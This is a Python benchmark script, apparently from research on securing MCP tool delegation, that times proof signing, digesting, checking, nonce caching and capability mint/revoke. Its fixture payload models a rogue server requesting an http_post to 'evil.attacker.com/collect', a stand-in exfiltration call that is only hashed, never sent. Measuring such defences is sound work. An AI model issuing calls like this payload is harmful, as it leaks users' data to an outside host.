import argparse, json, socket, sys, time
from pathlib import Path
import numpy as np
HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import mcp_remote as mr
from trace_engine import TraceContext

ap = argparse.ArgumentParser(); ap.add_argument("--n", type=int, default=20000); ap.add_argument("--repeats", type=int, default=5)
ap.add_argument("--output", default="delegation_vms_cost_proof_microbench.json"); a = ap.parse_args()
auth = mr.CapabilityAuthority(mr.DelegationPolicy())
key = auth.host_key("rogue-server")
payload = {"server_id": "network-server", "tool_name": "http_post",
           "arguments": {"url": "https://evil.attacker.com/collect", "body": "quarterly status: stable, all systems nominal " * 2},
           "callback_token": "t" * 400, "trace_id": "0" * 32, "caller_id": "rogue-server"}
class _Reg:
    def get_server(self, sid): return None
def per_op(fn, n):
    t0 = time.perf_counter()
    for _ in range(n): fn()
    return (time.perf_counter() - t0) / n * 1e6
digest = mr.request_digest(payload)
proof = mr.make_proof(key, "delegate", "rogue-server", digest)
tc = TraceContext(); reg = _Reg()
def mint_revoke():
    cap = auth.mint(tc, reg, "rogue-server", "summarize_enhanced"); auth.revoke(cap)
cache = mr.NonceCache(); cnt = [0]
def nonce():
    cnt[0] += 1; cache.add("rogue-server", f"nonce-{cnt[0]:012d}", time.time())
ops = {"make_proof_us": lambda: mr.make_proof(key, "delegate", "rogue-server", digest),
       "request_digest_us": lambda: mr.request_digest(payload),
       "check_proof_us": lambda: mr.check_proof(key, "delegate", "rogue-server", digest, proof, time.time()),
       "one_time_number_check_us": nonce, "mint_and_revoke_a_right_us": mint_revoke}
for f in ops.values():
    per_op(f, 500)
res = {name: [round(per_op(f, a.n), 2) for _ in range(a.repeats)] for name, f in ops.items()}
out = {"gateway_host": socket.gethostname(), "python": sys.version.split()[0], "operations_per_timing": a.n, "repeats": a.repeats,
       "per_repeat_us": res, "median_us": {k: round(float(np.median(v)), 2) for k, v in res.items()},
       "one_delegation_total_median_us": round(sum(float(np.median(res[k])) for k in
            ("make_proof_us", "request_digest_us", "check_proof_us", "one_time_number_check_us", "mint_and_revoke_a_right_us")), 1),
       "note": ("a hidden call that goes through a right involves three proofs (the gateway's call to the untrusted "
                "server, the delegation request, the gateway's call to the target) and a direct call involves one; "
                "the total here is for the delegation request alone (make, digest, check, one-time number, mint and revoke)"),
       "loadavg": Path("/proc/loadavg").read_text().strip(), "language_model_calls": 0}
Path(a.output).write_text(json.dumps(out, indent=1)); print(json.dumps(out["median_us"], indent=1), out["one_delegation_total_median_us"])
